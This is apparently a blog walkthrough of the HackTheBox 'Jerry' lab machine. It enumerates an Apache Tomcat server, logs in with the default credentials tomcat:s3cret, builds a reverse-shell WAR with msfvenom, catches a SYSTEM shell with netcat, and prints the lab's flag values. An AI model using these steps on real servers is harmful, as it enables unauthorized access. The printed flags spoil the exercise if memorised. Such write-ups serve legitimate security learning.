---
title: "Hackthebox Jerry Walkthrough"
description: "Hackthebox Jerry Walkthrough"
date: 2026-12-21 21:36:11 +0530
categories: [Walkthrough]
tags: [hackthebox,Jerry,Walkthrough,Windows]
image :
    path : /assets/img/jerry/banner.png
---

- Jerry is a Windows Easy Level Machine and honestly one of the shortest boxes on HackTheBox. It's just an `Apache Tomcat` manager with default credentials , we upload a malicious `WAR` file and since Tomcat runs as `SYSTEM` we instantly get the highest privilege , both flags in one file .

## <span style="color: DarkSalmon;"><b># Enumeration</b></span>
-----

- First we start with the nmap scan

```
â”Œâ”€â”€(kaliã‰¿kali)-[~]
â””â”€$ nmap -sC -sV -p- 10.10.10.95 --min-rate=3000 
Nmap scan report for 10.10.10.95
Host is up (0.24s latency).
PORT     STATE SERVICE VERSION
8080/tcp open  http    Apache Tomcat/Coyote JSP engine 1.1
|_http-title: Apache Tomcat/7.0.88
|_http-server-header: Apache-Coyote/1.1
|_http-favicon: Apache Tomcat
```

![](/assets/img/jerry/20250628155300.png)

- so only one port open , `8080` running `Apache Tomcat 7.0.88` . let's look at the web page .

![](/assets/img/jerry/20250628155314.png)

- it's the default Tomcat landing page . the first thing that comes to mind with Tomcat is the `Manager App` , because if we can get into the manager we can deploy a WAR file and get code execution . so i click on `Manager App` and it asks for credentials .

![](/assets/img/jerry/20250628155802.png)

- i cancel the login and it throws a `401` page , but the interesting part is that Tomcat shows the default credentials right there in its error page documentation . anyway Jerry is famous for one specific default cred pair .

![](/assets/img/jerry/20250628160210.png)

- i try `tomcat:s3cret` and i am straight into the Tomcat Manager . that's it , that is the foothold .

![](/assets/img/jerry/20250628160152.png)

## <span style="color: DarkSalmon;"><b># Exploitation</b></span>
-----

- now that i have access to the manager , i generate a malicious WAR payload with msfvenom

```
msfvenom -p java/jsp_shell_reverse_tcp LHOST=tun0 LPORT=4444 -f war -o shell.war
```

- then i upload and deploy this WAR file using the `Deploy` section of the manager app

![](/assets/img/jerry/20250628160327.png)

- after it is deployed it shows up in the applications list . i start my `nc` listener and then visit the deployed app path to trigger the reverse shell .

![](/assets/img/jerry/20250628160346.png)

- and i get a shell back . let me check who i am

![](/assets/img/jerry/20250628161712.png)

- and we are `nt authority\system` directly . no privilege escalation needed because Tomcat was running as SYSTEM , which is the whole point of this box .

## <span style="color: DarkSalmon;"><b># Privilege Escalation</b></span>
-----

- nothing to escalate here , we already landed as SYSTEM . both the flags are stored together in a single file on the Administrator's desktop , cheekily named `2 for the price of 1.txt` .

![](/assets/img/jerry/20250628161818.png)

```
C:\Users\Administrator\Desktop\flags>type "2 for the price of 1.txt"
user.txt
7004dbcef0f854e0fb401875f26ebd00

root.txt
04a8b36e1545a455393d067e772fe90e
```

- and that is Jerry done . probably the fastest root on the whole platform , just default Tomcat creds and a WAR upload .

## <span style="color: DarkSalmon;"><b># Final Thoughts</b></span>
--------
I hope this blog continues to be helpful in your learning journey!. If you find this blog helpful, Iâ€™d love to hear your thoughts ; my inbox is always open for feedback. Please excuse any typos, and feel free to point them out so I can correct them. Thanks for understanding and happy learning!. You can contact me on Linkedin and Twitter <br>
[linkdin](https://www.linkedin.com/in/hitesh-sharma-413862245/) <br>
[Twitter](https://x.com/Archtrmntor)<br>
